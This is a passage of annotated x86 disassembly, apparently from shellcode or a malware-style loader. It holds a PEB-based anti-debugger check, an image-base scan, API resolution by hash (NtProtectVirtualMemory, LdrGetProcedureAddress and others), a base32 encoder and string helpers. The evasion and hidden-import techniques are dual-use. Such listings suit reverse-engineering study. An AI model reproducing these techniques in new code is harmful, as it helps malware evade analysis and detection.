00001e38: 56                         push esi
00001e39: 81 ec 44 02 00 00          sub esp, 0x244
00001e3f: 8d b4 24 2c 01 00 00       lea esi, [esp + 0x12c]
00001e46: 89 f7                      mov edi, esi
00001e48: f3 ab                      rep stosd dword ptr es:[edi], eax
00001e4a: 64 8b 15 30 00 00 00       mov edx, dword ptr fs:[0x30]
00001e51: 0f b6 42 68                movzx eax, byte ptr [edx + 0x68]
00001e55: 83 e0 70                   and eax, 0x70
00001e58: 3c 70                      cmp al, 0x70
00001e5a: 0f 84 c0 01 00 00          je 0x2020
00001e60: 8b 42 0c                   mov eax, dword ptr [edx + 0xc]
00001e63: eb 06                      jmp 0x1e6b
00001e65: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001e68: 83 e8 01                   sub eax, 1
00001e6b: 66 81 38 4d 5a             cmp word ptr [eax], 0x5a4d   ; literal "MZ"
00001e70: 75 f6                      jne 0x1e68
00001e72: 8b 50 3c                   mov edx, dword ptr [eax + 0x3c]
00001e75: 8d 4a c0                   lea ecx, [edx - 0x40]
00001e78: 81 f9 bf 03 00 00          cmp ecx, 0x3bf
00001e7e: 77 e8                      ja 0x1e68
00001e80: 81 3c 10 50 45 00 00       cmp dword ptr [eax + edx], 0x4550
00001e87: 75 df                      jne 0x1e68
00001e89: 89 34 24                   mov dword ptr [esp], esi
00001e8c: 89 44 24 08                mov dword ptr [esp + 8], eax
00001e90: c7 44 24 04 cb 8e d3 7c    mov dword ptr [esp + 4], 0x7cd38ecb   ; API hash 0x7cd38ecb -> RtlFreeHeap
00001e98: 89 84 24 a0 01 00 00       mov dword ptr [esp + 0x1a0], eax
00001e9f: e8 6c e5 ff ff             call 0x410
00001ea4: 89 34 24                   mov dword ptr [esp], esi
00001ea7: 89 84 24 c4 01 00 00       mov dword ptr [esp + 0x1c4], eax
00001eae: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001eb5: c7 44 24 04 3a c3 6e 5a    mov dword ptr [esp + 4], 0x5a6ec33a   ; API hash 0x5a6ec33a -> sprintf
00001ebd: 89 44 24 08                mov dword ptr [esp + 8], eax
00001ec1: e8 4a e5 ff ff             call 0x410
00001ec6: 89 34 24                   mov dword ptr [esp], esi
00001ec9: 89 84 24 b4 01 00 00       mov dword ptr [esp + 0x1b4], eax
00001ed0: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001ed7: c7 44 24 04 10 39 1f ce    mov dword ptr [esp + 4], 0xce1f3910   ; API hash 0xce1f3910 -> NtProtectVirtualMemory
00001edf: 89 44 24 08                mov dword ptr [esp + 8], eax
00001ee3: e8 28 e5 ff ff             call 0x410
00001ee8: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001ef0: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ef8: 89 04 24                   mov dword ptr [esp], eax
00001efb: 89 84 24 cc 01 00 00       mov dword ptr [esp + 0x1cc], eax
00001f02: e8 29 e9 ff ff             call 0x830
00001f07: 66 89 84 24 e6 01 00 00    mov word ptr [esp + 0x1e6], ax
00001f0f: 8b 84 24 cc 01 00 00       mov eax, dword ptr [esp + 0x1cc]
00001f16: 89 04 24                   mov dword ptr [esp], eax
00001f19: e8 32 e7 ff ff             call 0x650
00001f1e: 89 34 24                   mov dword ptr [esp], esi
00001f21: 89 84 24 f4 01 00 00       mov dword ptr [esp + 0x1f4], eax
00001f28: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001f2f: c7 44 24 04 4c 6c 1b 45    mov dword ptr [esp + 4], 0x451b6c4c   ; API hash 0x451b6c4c -> LdrGetDllHandleEx
00001f37: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f3b: e8 d0 e4 ff ff             call 0x410
00001f40: 89 34 24                   mov dword ptr [esp], esi
00001f43: 89 84 24 d4 01 00 00       mov dword ptr [esp + 0x1d4], eax
00001f4a: 8b 84 24 a0 01 00 00       mov eax, dword ptr [esp + 0x1a0]
00001f51: c7 44 24 04 25 f8 e6 12    mov dword ptr [esp + 4], 0x12e6f825   ; API hash 0x12e6f825 -> LdrGetProcedureAddress
00001f59: 89 44 24 08                mov dword ptr [esp + 8], eax
00001f5d: e8 ae e4 ff ff             call 0x410
00001f62: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00001f6a: c7 44 24 04 5a 3d 6e fe    mov dword ptr [esp + 4], 0xfe6e3d5a   ; module-name hash 0xfe6e3d5a -> kernel32.dll
00001f72: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001f79: 89 84 24 d0 01 00 00       mov dword ptr [esp + 0x1d0], eax
00001f80: c7 84 24 24 01 00 00 00 00 00 00 mov dword ptr [esp + 0x124], 0
00001f8b: c7 84 24 28 01 00 00 00 00 00 00 mov dword ptr [esp + 0x128], 0
00001f96: e8 95 e5 ff ff             call 0x530
00001f9b: 89 04 24                   mov dword ptr [esp], eax
00001f9e: 89 84 24 28 01 00 00       mov dword ptr [esp + 0x128], eax
00001fa5: e8 f6 05 00 00             call 0x25a0
00001faa: c7 44 24 08 00 00 00 00    mov dword ptr [esp + 8], 0
00001fb2: 01 c0                      add eax, eax
00001fb4: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001fbc: 66 89 84 24 24 01 00 00    mov word ptr [esp + 0x124], ax
00001fc4: 83 c0 02                   add eax, 2
00001fc7: 66 89 84 24 26 01 00 00    mov word ptr [esp + 0x126], ax
00001fcf: 8d 84 24 a4 01 00 00       lea eax, [esp + 0x1a4]
00001fd6: 89 44 24 10                mov dword ptr [esp + 0x10], eax
00001fda: 8d 84 24 24 01 00 00       lea eax, [esp + 0x124]
00001fe1: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
00001fe5: c7 04 24 01 00 00 00       mov dword ptr [esp], 1
00001fec: ff 94 24 d4 01 00 00       call dword ptr [esp + 0x1d4]
00001ff3: b9 45 00 00 00             mov ecx, 0x45
00001ff8: 83 ec 14                   sub esp, 0x14
00001ffb: 8b 84 24 54 02 00 00       mov eax, dword ptr [esp + 0x254]
00002002: 89 e7                      mov edi, esp
00002004: 89 84 24 18 01 00 00       mov dword ptr [esp + 0x118], eax
0000200b: 8b 84 24 50 02 00 00       mov eax, dword ptr [esp + 0x250]
00002012: 89 84 24 14 01 00 00       mov dword ptr [esp + 0x114], eax
00002019: f3 a5                      rep movsd dword ptr es:[edi], dword ptr [esi]
0000201b: e8 e0 f1 ff ff             call 0x1200
00002020: 81 c4 44 02 00 00          add esp, 0x244
00002026: 5e                         pop esi
00002027: 5f                         pop edi
00002028: c3                         ret
00002029: 90                         nop
0000202a: 90                         nop
0000202b: 90                         nop
0000202c: 90                         nop
0000202d: 90                         nop
0000202e: 90                         nop
0000202f: 90                         nop
00002030: 8b 54 24 04                mov edx, dword ptr [esp + 4]
00002034: 85 d2                      test edx, edx
00002036: 74 28                      je 0x2060
00002038: 0f be 02                   movsx eax, byte ptr [edx]
0000203b: 31 c9                      xor ecx, ecx
0000203d: 83 e8 30                   sub eax, 0x30
00002040: 83 f8 09                   cmp eax, 9
00002043: 77 17                      ja 0x205c
00002045: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002048: 8d 0c 89                   lea ecx, [ecx + ecx*4]
0000204b: 83 c2 01                   add edx, 1
0000204e: 8d 0c 48                   lea ecx, [eax + ecx*2]
00002051: 0f be 02                   movsx eax, byte ptr [edx]
00002054: 83 e8 30                   sub eax, 0x30
00002057: 83 f8 09                   cmp eax, 9
0000205a: 76 ec                      jbe 0x2048
0000205c: 89 c8                      mov eax, ecx
0000205e: c3                         ret
0000205f: 90                         nop
00002060: 31 c9                      xor ecx, ecx
00002062: 89 c8                      mov eax, ecx
00002064: c3                         ret
00002065: 90                         nop
00002066: 90                         nop
00002067: 90                         nop
00002068: 90                         nop
00002069: 90                         nop
0000206a: 90                         nop
0000206b: 90                         nop
0000206c: 90                         nop
0000206d: 90                         nop
0000206e: 90                         nop
0000206f: 90                         nop
00002070: 55                         push ebp
00002071: 57                         push edi
00002072: 56                         push esi
00002073: 53                         push ebx
00002074: 83 ec 3c                   sub esp, 0x3c
00002077: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
0000207b: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
0000207f: 8d 6c 24 2c                lea ebp, [esp + 0x2c]
00002083: c7 44 24 18 00 00 00 00    mov dword ptr [esp + 0x18], 0
0000208b: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
0000208f: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00002097: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
0000209b: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
000020a3: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
000020ab: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000020b3: 89 34 24                   mov dword ptr [esp], esi
000020b6: ff 93 0c 01 00 00          call dword ptr [ebx + 0x10c]
000020bc: 83 ec 1c                   sub esp, 0x1c
000020bf: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
000020c3: 64 8b 15 18 00 00 00       mov edx, dword ptr fs:[0x18]
000020ca: 83 c0 01                   add eax, 1
000020cd: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
000020d5: 89 44 24 08                mov dword ptr [esp + 8], eax
000020d9: 8b 42 30                   mov eax, dword ptr [edx + 0x30]
000020dc: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000020df: 89 04 24                   mov dword ptr [esp], eax
000020e2: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
000020e8: 89 07                      mov dword ptr [edi], eax
000020ea: 83 ec 0c                   sub esp, 0xc
000020ed: 85 c0                      test eax, eax
000020ef: 74 7f                      je 0x2170
000020f1: 89 34 24                   mov dword ptr [esp], esi
000020f4: c7 44 24 18 00 00 00 00    mov dword ptr [esp + 0x18], 0
000020fc: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00002104: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
00002108: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000210c: c7 44 24 08 01 00 00 00    mov dword ptr [esp + 8], 1
00002114: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000211c: ff 93 0c 01 00 00          call dword ptr [ebx + 0x10c]
00002122: 83 ec 1c                   sub esp, 0x1c
00002125: 89 c6                      mov esi, eax
00002127: 85 c0                      test eax, eax
00002129: 75 35                      jne 0x2160
0000212b: 8b 17                      mov edx, dword ptr [edi]
0000212d: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00002133: 89 54 24 08                mov dword ptr [esp + 8], edx
00002137: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
0000213f: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00002142: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00002145: 89 04 24                   mov dword ptr [esp], eax
00002148: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
0000214e: 89 f0                      mov eax, esi
00002150: 83 ec 0c                   sub esp, 0xc
00002153: 83 c4 3c                   add esp, 0x3c
00002156: 5b                         pop ebx
00002157: 5e                         pop esi
00002158: 5f                         pop edi
00002159: 5d                         pop ebp
0000215a: c3                         ret
0000215b: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000215f: 90                         nop
00002160: 8b 74 24 2c                mov esi, dword ptr [esp + 0x2c]
00002164: 83 c4 3c                   add esp, 0x3c
00002167: 5b                         pop ebx
00002168: 89 f0                      mov eax, esi
0000216a: 5e                         pop esi
0000216b: 5f                         pop edi
0000216c: 5d                         pop ebp
0000216d: c3                         ret
0000216e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002170: 83 c4 3c                   add esp, 0x3c
00002173: be 7a 00 00 00             mov esi, 0x7a
00002178: 5b                         pop ebx
00002179: 89 f0                      mov eax, esi
0000217b: 5e                         pop esi
0000217c: 5f                         pop edi
0000217d: 5d                         pop ebp
0000217e: c3                         ret
0000217f: 90                         nop
00002180: 55                         push ebp
00002181: 57                         push edi
00002182: 56                         push esi
00002183: 53                         push ebx
00002184: 83 ec 5c                   sub esp, 0x5c
00002187: 8b 54 24 78                mov edx, dword ptr [esp + 0x78]
0000218b: c7 44 24 2f 41 42 43 44    mov dword ptr [esp + 0x2f], 0x44434241   ; literal "ABCD"
00002193: c7 44 24 33 45 46 47 48    mov dword ptr [esp + 0x33], 0x48474645   ; literal "EFGH"
0000219b: 01 d2                      add edx, edx
0000219d: c7 44 24 37 49 4a 4b 4c    mov dword ptr [esp + 0x37], 0x4c4b4a49   ; literal "IJKL"
000021a5: c7 44 24 3b 4d 4e 4f 50    mov dword ptr [esp + 0x3b], 0x504f4e4d   ; literal "MNOP"
000021ad: c7 44 24 3f 51 52 53 54    mov dword ptr [esp + 0x3f], 0x54535251   ; literal "QRST"
000021b5: c7 44 24 43 55 56 57 58    mov dword ptr [esp + 0x43], 0x58575655   ; literal "UVWX"
000021bd: c7 44 24 47 59 5a 32 33    mov dword ptr [esp + 0x47], 0x33325a59   ; literal "YZ23"
000021c5: c7 44 24 4b 34 35 36 37    mov dword ptr [esp + 0x4b], 0x37363534   ; literal "4567"
000021cd: c6 44 24 4f 00             mov byte ptr [esp + 0x4f], 0
000021d2: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000021d8: 89 54 24 08                mov dword ptr [esp + 8], edx
000021dc: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
000021e4: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000021e7: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000021ea: 89 04 24                   mov dword ptr [esp], eax
000021ed: 8b 44 24 70                mov eax, dword ptr [esp + 0x70]
000021f1: ff 90 90 00 00 00          call dword ptr [eax + 0x90]
000021f7: 83 ec 0c                   sub esp, 0xc
000021fa: 89 c5                      mov ebp, eax
000021fc: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
00002200: 89 28                      mov dword ptr [eax], ebp
00002202: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002206: 85 c0                      test eax, eax
00002208: 0f 84 ef 00 00 00          je 0x22fd
0000220e: c7 44 24 10 00 00 00 00    mov dword ptr [esp + 0x10], 0
00002216: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
0000221e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00002220: 8b 44 24 78                mov eax, dword ptr [esp + 0x78]
00002224: 2b 44 24 10                sub eax, dword ptr [esp + 0x10]
00002228: bf 05 00 00 00             mov edi, 5
0000222d: 83 f8 05                   cmp eax, 5
00002230: 0f 46 f8                   cmovbe edi, eax
00002233: 31 d2                      xor edx, edx
00002235: 8d 47 ff                   lea eax, [edi - 1]
00002238: 89 7c 24 18                mov dword ptr [esp + 0x18], edi
0000223c: 89 44 24 1c                mov dword ptr [esp + 0x1c], eax
00002240: eb 2e                      jmp 0x2270
00002242: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002248: 89 d9                      mov ecx, ebx
0000224a: d3 f8                      sar eax, cl
0000224c: 89 c1                      mov ecx, eax
0000224e: 89 c8                      mov eax, ecx
00002250: 8b 7c 24 14                mov edi, dword ptr [esp + 0x14]
00002254: 01 d5                      add ebp, edx
00002256: 83 c2 01                   add edx, 1
00002259: 83 e0 1f                   and eax, 0x1f
0000225c: 0f b6 44 04 2f             movzx eax, byte ptr [esp + eax + 0x2f]
00002261: 88 44 3d 00                mov byte ptr [ebp + edi], al
00002265: 83 fa 08                   cmp edx, 8
00002268: 74 74                      je 0x22de
0000226a: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
0000226e: 8b 28                      mov ebp, dword ptr [eax]
00002270: 8d 0c 92                   lea ecx, [edx + edx*4]
00002273: bb 03 00 00 00             mov ebx, 3
00002278: 89 ce                      mov esi, ecx
0000227a: 83 e1 07                   and ecx, 7
0000227d: c1 fe 03                   sar esi, 3
00002280: 29 cb                      sub ebx, ecx
00002282: 39 74 24 18                cmp dword ptr [esp + 0x18], esi
00002286: 7e 38                      jle 0x22c0
00002288: 8b 44 24 10                mov eax, dword ptr [esp + 0x10]
0000228c: 8d 3c 06                   lea edi, [esi + eax]
0000228f: 8b 44 24 74                mov eax, dword ptr [esp + 0x74]
00002293: 0f b6 04 38                movzx eax, byte ptr [eax + edi]
00002297: 85 db                      test ebx, ebx
00002299: 7f ad                      jg 0x2248
0000229b: 83 e9 03                   sub ecx, 3
0000229e: d3 e0                      shl eax, cl
000022a0: 89 c1                      mov ecx, eax
000022a2: 85 db                      test ebx, ebx
000022a4: 74 a8                      je 0x224e
000022a6: 39 74 24 1c                cmp dword ptr [esp + 0x1c], esi
000022aa: 7e a2                      jle 0x224e
000022ac: 8b 74 24 74                mov esi, dword ptr [esp + 0x74]
000022b0: 8d 4b 08                   lea ecx, [ebx + 8]
000022b3: 0f b6 74 3e 01             movzx esi, byte ptr [esi + edi + 1]
000022b8: d3 fe                      sar esi, cl
000022ba: 89 f1                      mov ecx, esi
000022bc: 09 c1                      or ecx, eax
000022be: eb 8e                      jmp 0x224e
000022c0: 8b 7c 24 14                mov edi, dword ptr [esp + 0x14]
000022c4: 8b 4c 24 7c                mov ecx, dword ptr [esp + 0x7c]
000022c8: 8d 04 17                   lea eax, [edi + edx]
000022cb: 8d 57 08                   lea edx, [edi + 8]
000022ce: eb 02                      jmp 0x22d2
000022d0: 8b 29                      mov ebp, dword ptr [ecx]
000022d2: c6 44 05 00 3d             mov byte ptr [ebp + eax], 0x3d
000022d7: 83 c0 01                   add eax, 1
000022da: 39 c2                      cmp edx, eax
000022dc: 75 f2                      jne 0x22d0
000022de: 83 44 24 10 05             add dword ptr [esp + 0x10], 5
000022e3: 8b 44 24 10                mov eax, dword ptr [esp + 0x10]
000022e7: 83 44 24 14 08             add dword ptr [esp + 0x14], 8
000022ec: 39 44 24 78                cmp dword ptr [esp + 0x78], eax
000022f0: 76 13                      jbe 0x2305
000022f2: 8b 44 24 7c                mov eax, dword ptr [esp + 0x7c]
000022f6: 8b 28                      mov ebp, dword ptr [eax]
000022f8: e9 23 ff ff ff             jmp 0x2220
000022fd: c7 44 24 14 00 00 00 00    mov dword ptr [esp + 0x14], 0
00002305: 8b 44 24 14                mov eax, dword ptr [esp + 0x14]
00002309: 83 c4 5c                   add esp, 0x5c
0000230c: 5b                         pop ebx
0000230d: 5e                         pop esi
0000230e: 5f                         pop edi
0000230f: 5d                         pop ebp
00002310: c3                         ret
00002311: 90                         nop
00002312: 90                         nop
00002313: 90                         nop
00002314: 90                         nop
00002315: 90                         nop
00002316: 90                         nop
00002317: 90                         nop
00002318: 90                         nop
00002319: 90                         nop
0000231a: 90                         nop
0000231b: 90                         nop
0000231c: 90                         nop
0000231d: 90                         nop
0000231e: 90                         nop
0000231f: 90                         nop
00002320: 55                         push ebp
00002321: 57                         push edi
00002322: 56                         push esi
00002323: 53                         push ebx
00002324: 83 ec 3c                   sub esp, 0x3c
00002327: 8b 5c 24 50                mov ebx, dword ptr [esp + 0x50]
0000232b: 8b 74 24 54                mov esi, dword ptr [esp + 0x54]
0000232f: 8d 6c 24 2c                lea ebp, [esp + 0x2c]
00002333: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
0000233b: 8b 7c 24 58                mov edi, dword ptr [esp + 0x58]
0000233f: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
00002343: c7 44 24 08 01 00 00 40    mov dword ptr [esp + 8], 0x40000001
0000234b: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000234f: 89 34 24                   mov dword ptr [esp], esi
00002352: ff 93 10 01 00 00          call dword ptr [ebx + 0x110]
00002358: 83 ec 14                   sub esp, 0x14
0000235b: 8b 44 24 2c                mov eax, dword ptr [esp + 0x2c]
0000235f: 64 8b 0d 18 00 00 00       mov ecx, dword ptr fs:[0x18]
00002366: 83 c0 01                   add eax, 1
00002369: c7 44 24 04 08 00 00 00    mov dword ptr [esp + 4], 8
00002371: 89 44 24 08                mov dword ptr [esp + 8], eax
00002375: 8b 41 30                   mov eax, dword ptr [ecx + 0x30]
00002378: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000237b: 89 04 24                   mov dword ptr [esp], eax
0000237e: ff 93 90 00 00 00          call dword ptr [ebx + 0x90]
00002384: 83 ec 0c                   sub esp, 0xc
00002387: 8b 54 24 5c                mov edx, dword ptr [esp + 0x5c]
0000238b: 89 02                      mov dword ptr [edx], eax
0000238d: 85 c0                      test eax, eax
0000238f: 74 6f                      je 0x2400
00002391: 89 34 24                   mov dword ptr [esp], esi
00002394: 89 6c 24 10                mov dword ptr [esp + 0x10], ebp
00002398: 89 44 24 0c                mov dword ptr [esp + 0xc], eax
0000239c: c7 44 24 08 01 00 00 40    mov dword ptr [esp + 8], 0x40000001
000023a4: 89 7c 24 04                mov dword ptr [esp + 4], edi
000023a8: ff 93 10 01 00 00          call dword ptr [ebx + 0x110]
000023ae: 83 ec 14                   sub esp, 0x14
000023b1: 89 c6                      mov esi, eax
000023b3: 85 c0                      test eax, eax
000023b5: 75 39                      jne 0x23f0
000023b7: 8b 4c 24 5c                mov ecx, dword ptr [esp + 0x5c]
000023bb: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000023c1: 8b 11                      mov edx, dword ptr [ecx]
000023c3: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000023cb: 89 54 24 08                mov dword ptr [esp + 8], edx
000023cf: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000023d2: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000023d5: 89 04 24                   mov dword ptr [esp], eax
000023d8: ff 93 98 00 00 00          call dword ptr [ebx + 0x98]
000023de: 89 f0                      mov eax, esi
000023e0: 83 ec 0c                   sub esp, 0xc
000023e3: 83 c4 3c                   add esp, 0x3c
000023e6: 5b                         pop ebx
000023e7: 5e                         pop esi
000023e8: 5f                         pop edi
000023e9: 5d                         pop ebp
000023ea: c3                         ret
000023eb: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000023ef: 90                         nop
000023f0: 83 c4 3c                   add esp, 0x3c
000023f3: be 01 00 00 00             mov esi, 1
000023f8: 5b                         pop ebx
000023f9: 89 f0                      mov eax, esi
000023fb: 5e                         pop esi
000023fc: 5f                         pop edi
000023fd: 5d                         pop ebp
000023fe: c3                         ret
000023ff: 90                         nop
00002400: 83 c4 3c                   add esp, 0x3c
00002403: be 7a 00 00 00             mov esi, 0x7a
00002408: 5b                         pop ebx
00002409: 89 f0                      mov eax, esi
0000240b: 5e                         pop esi
0000240c: 5f                         pop edi
0000240d: 5d                         pop ebp
0000240e: c3                         ret
0000240f: 90                         nop
00002410: 57                         push edi
00002411: 56                         push esi
00002412: 8b 44 24 0c                mov eax, dword ptr [esp + 0xc]
00002416: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
0000241a: 8b 4c 24 14                mov ecx, dword ptr [esp + 0x14]
0000241e: 85 c0                      test eax, eax
00002420: 74 1e                      je 0x2440
00002422: 85 f6                      test esi, esi
00002424: 74 1a                      je 0x2440
00002426: 8d 14 08                   lea edx, [eax + ecx]
00002429: 89 c7                      mov edi, eax
0000242b: 85 c9                      test ecx, ecx
0000242d: 74 06                      je 0x2435
0000242f: 90                         nop
00002430: a4                         movsb byte ptr es:[edi], byte ptr [esi]
00002431: 39 d7                      cmp edi, edx
00002433: 75 fb                      jne 0x2430
00002435: 5e                         pop esi
00002436: 5f                         pop edi
00002437: c3                         ret
00002438: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
0000243f: 90                         nop
00002440: 31 c0                      xor eax, eax
00002442: 5e                         pop esi
00002443: 5f                         pop edi
00002444: c3                         ret
00002445: 90                         nop
00002446: 90                         nop
00002447: 90                         nop
00002448: 90                         nop
00002449: 90                         nop
0000244a: 90                         nop
0000244b: 90                         nop
0000244c: 90                         nop
0000244d: 90                         nop
0000244e: 90                         nop
0000244f: 90                         nop
00002450: 57                         push edi
00002451: 56                         push esi
00002452: 53                         push ebx
00002453: 8b 4c 24 10                mov ecx, dword ptr [esp + 0x10]
00002457: 8b 74 24 14                mov esi, dword ptr [esp + 0x14]
0000245b: 85 c9                      test ecx, ecx
0000245d: 74 33                      je 0x2492
0000245f: 85 f6                      test esi, esi
00002461: 74 2f                      je 0x2492
00002463: 89 f0                      mov eax, esi
00002465: e8 a6 00 00 00             call 0x2510
0000246a: 89 c3                      mov ebx, eax
0000246c: 89 c8                      mov eax, ecx
0000246e: e8 9d 00 00 00             call 0x2510
00002473: 8d 3c 01                   lea edi, [ecx + eax]
00002476: 85 db                      test ebx, ebx
00002478: 74 15                      je 0x248f
0000247a: 8d 04 1e                   lea eax, [esi + ebx]
0000247d: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002480: a4                         movsb byte ptr es:[edi], byte ptr [esi]
00002481: 39 c6                      cmp esi, eax
00002483: 75 fb                      jne 0x2480
00002485: 89 c8                      mov eax, ecx
00002487: e8 84 00 00 00             call 0x2510
0000248c: 8d 3c 01                   lea edi, [ecx + eax]
0000248f: c6 07 00                   mov byte ptr [edi], 0
00002492: 5b                         pop ebx
00002493: 5e                         pop esi
00002494: 5f                         pop edi
00002495: c3                         ret
00002496: 90                         nop
00002497: 90                         nop
00002498: 90                         nop
00002499: 90                         nop
0000249a: 90                         nop
0000249b: 90                         nop
0000249c: 90                         nop
0000249d: 90                         nop
0000249e: 90                         nop
0000249f: 90                         nop
000024a0: 56                         push esi
000024a1: 53                         push ebx
000024a2: 8b 5c 24 0c                mov ebx, dword ptr [esp + 0xc]
000024a6: 8b 74 24 10                mov esi, dword ptr [esp + 0x10]
000024aa: 85 db                      test ebx, ebx
000024ac: 74 3a                      je 0x24e8
000024ae: 85 f6                      test esi, esi
000024b0: 74 36                      je 0x24e8
000024b2: 31 c0                      xor eax, eax
000024b4: eb 11                      jmp 0x24c7
000024b6: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024bd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024c0: 83 c0 01                   add eax, 1
000024c3: 38 ca                      cmp dl, cl
000024c5: 75 19                      jne 0x24e0
000024c7: 0f b6 14 03                movzx edx, byte ptr [ebx + eax]
000024cb: 0f b6 0c 06                movzx ecx, byte ptr [esi + eax]
000024cf: 84 d2                      test dl, dl
000024d1: 75 ed                      jne 0x24c0
000024d3: 0f b6 c1                   movzx eax, cl
000024d6: f7 d8                      neg eax
000024d8: 5b                         pop ebx
000024d9: 5e                         pop esi
000024da: c3                         ret
000024db: 8d 74 26 00                lea esi, [esi]   ; GAS-encoding override (exact bytes)
000024df: 90                         nop
000024e0: 0f b6 c2                   movzx eax, dl
000024e3: 5b                         pop ebx
000024e4: 5e                         pop esi
000024e5: 29 c8                      sub eax, ecx
000024e7: c3                         ret
000024e8: b8 ff ff ff ff             mov eax, 0xffffffff
000024ed: eb e9                      jmp 0x24d8
000024ef: 90                         nop
000024f0: 8b 44 24 04                mov eax, dword ptr [esp + 4]
000024f4: 85 c0                      test eax, eax
000024f6: 74 08                      je 0x2500
000024f8: e9 13 00 00 00             jmp 0x2510   ; GAS-encoding override (exact bytes)
000024fd: 8d 76 00                   lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002500: 31 c0                      xor eax, eax
00002502: c3                         ret
00002503: 90                         nop
00002504: 90                         nop
00002505: 90                         nop
00002506: 90                         nop
00002507: 90                         nop
00002508: 90                         nop
00002509: 90                         nop
0000250a: 90                         nop
0000250b: 90                         nop
0000250c: 90                         nop
0000250d: 90                         nop
0000250e: 90                         nop
0000250f: 90                         nop
00002510: 89 c2                      mov edx, eax
00002512: 31 c0                      xor eax, eax
00002514: 80 3a 00                   cmp byte ptr [edx], 0
00002517: 74 17                      je 0x2530
00002519: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002520: 83 c0 01                   add eax, 1
00002523: 80 3c 02 00                cmp byte ptr [edx + eax], 0
00002527: 75 f7                      jne 0x2520
00002529: c3                         ret
0000252a: 8d b6 00 00 00 00          lea esi, [esi]   ; GAS-encoding override (exact bytes)
00002530: c3                         ret
00002531: 90                         nop
00002532: 90                         nop
00002533: 90                         nop
00002534: 90                         nop
00002535: 90                         nop
00002536: 90                         nop
00002537: 90                         nop
00002538: 90                         nop
00002539: 90                         nop
0000253a: 90                         nop
0000253b: 90                         nop
0000253c: 90                         nop
0000253d: 90                         nop
0000253e: 90                         nop
0000253f: 90                         nop
00002540: 56                         push esi
00002541: 53                         push ebx
00002542: 8b 4c 24 0c                mov ecx, dword ptr [esp + 0xc]
00002546: 8b 5c 24 10                mov ebx, dword ptr [esp + 0x10]
0000254a: 85 c9                      test ecx, ecx
0000254c: 74 42                      je 0x2590
0000254e: 85 db                      test ebx, ebx
00002550: 74 3e                      je 0x2590
00002552: 0f b6 33                   movzx esi, byte ptr [ebx]
00002555: 89 c8                      mov eax, ecx
00002557: 89 f2                      mov edx, esi
00002559: 84 d2                      test dl, dl
0000255b: 75 06                      jne 0x2563
0000255d: eb 2b                      jmp 0x258a
0000255f: 90                         nop
00002560: 83 c1 01                   add ecx, 1
00002563: 0f b6 01                   movzx eax, byte ptr [ecx]
00002566: 84 c0                      test al, al
00002568: 74 26                      je 0x2590
0000256a: 89 f2                      mov edx, esi
0000256c: 38 c2                      cmp dl, al
0000256e: 75 f0                      jne 0x2560
